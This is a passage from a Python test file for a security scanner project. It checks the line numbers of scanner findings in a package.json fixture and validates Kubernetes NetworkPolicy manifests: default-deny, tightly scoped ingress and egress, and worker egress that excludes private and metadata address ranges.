    assert _build_json_key_line_index(pkg_doc)['"next"'] == 5
    pkg_findings = scanner.scan_file(pkg_doc, "package.json")
    comp_next = [f for f in pkg_findings if "SCA-COMP-001" in f.title]
    npm_hook = [f for f in pkg_findings if "SCA-NPM-001" in f.title]
    assert len(comp_next) == 1 and comp_next[0].line_number == 5
    assert len(npm_hook) == 1 and npm_hook[0].line_number == 9


def test_k8s_networkpolicy_matches_deployment_labels_and_namespace() -> None:
    """Valida k8s/networkpolicy.yaml contra namespace e labels de k8s/deployment.yaml."""
    dep_docs = list(yaml.safe_load_all((REPO_ROOT / "k8s" / "deployment.yaml").read_text("utf-8")))
    netpol_docs = list(
        yaml.safe_load_all((REPO_ROOT / "k8s" / "networkpolicy.yaml").read_text("utf-8"))
    )

    assert len(netpol_docs) == 3
    by_name = {doc["metadata"]["name"]: doc for doc in netpol_docs}
    dep_by_comp = {
        doc["spec"]["template"]["metadata"]["labels"]["app.kubernetes.io/component"]: doc
        for doc in dep_docs
    }

    for doc in netpol_docs:
        assert doc["apiVersion"] == "networking.k8s.io/v1"
        assert doc["kind"] == "NetworkPolicy"
        assert doc["metadata"]["namespace"] == "secsentinel"

    assert by_name["secsentinel-default-deny"]["spec"]["podSelector"] == {}
    assert set(by_name["secsentinel-default-deny"]["spec"]["policyTypes"]) == {
        "Ingress",
        "Egress",
    }

    api_pol = by_name["secsentinel-api-netpol"]["spec"]
    assert api_pol["podSelector"]["matchLabels"] == (
        dep_by_comp["api"]["spec"]["template"]["metadata"]["labels"]
    )
    # RT-O5-01: ingress com from: AND (namespaceSelector + podSelector no mesmo item).
    assert api_pol["ingress"][0]["from"] == [
        {
            "namespaceSelector": {
                "matchLabels": {"kubernetes.io/metadata.name": "ingress-nginx"}
            },
            "podSelector": {"matchLabels": {"app.kubernetes.io/name": "ingress-nginx"}},
        }
    ]
    assert api_pol["ingress"][0]["ports"] == [{"protocol": "TCP", "port": 8000}]
    # Todas as regras egress devem possuir to: explícito; DNS sem UDP 5353.
    assert all("to" in r and r["to"] for r in api_pol["egress"])
    api_egress_ports = {(p["protocol"], p["port"]) for r in api_pol["egress"] for p in r["ports"]}
    assert api_egress_ports == {
        ("UDP", 53),
        ("TCP", 53),
        ("TCP", 5432),
        ("TCP", 6379),
    }
    assert api_pol["egress"][0]["to"] == [
        {
            "namespaceSelector": {
                "matchLabels": {"kubernetes.io/metadata.name": "kube-system"}
            },
            "podSelector": {"matchLabels": {"k8s-app": "kube-dns"}},
        }
    ]

    worker_pol = by_name["secsentinel-worker-netpol"]["spec"]
    assert worker_pol["podSelector"]["matchLabels"] == (
        dep_by_comp["worker"]["spec"]["template"]["metadata"]["labels"]
    )
    assert "ingress" not in worker_pol
    assert all("to" in r and r["to"] for r in worker_pol["egress"])
    public_rule = next(r for r in worker_pol["egress"] if "ipBlock" in r["to"][0])
    ip_block = public_rule["to"][0]["ipBlock"]
    assert ip_block["cidr"] == "0.0.0.0/0"
    assert set(ip_block["except"]) == {
        "0.0.0.0/8",
        "10.0.0.0/8",
        "100.64.0.0/10",
        "127.0.0.0/8",
        "168.63.129.16/32",
        "169.254.0.0/16",
        "172.16.0.0/12",
        "192.0.0.0/24",
        "192.0.2.0/24",
        "192.168.0.0/16",
        "198.18.0.0/15",
        "198.51.100.0/24",
        "203.0.113.0/24",
        "224.0.0.0/4",
        "240.0.0.0/4",
        "255.255.255.255/32",
    }
    assert {(p["protocol"], p["port"]) for p in public_rule["ports"]} == {
        ("TCP", 80),
        ("TCP", 443),
    }
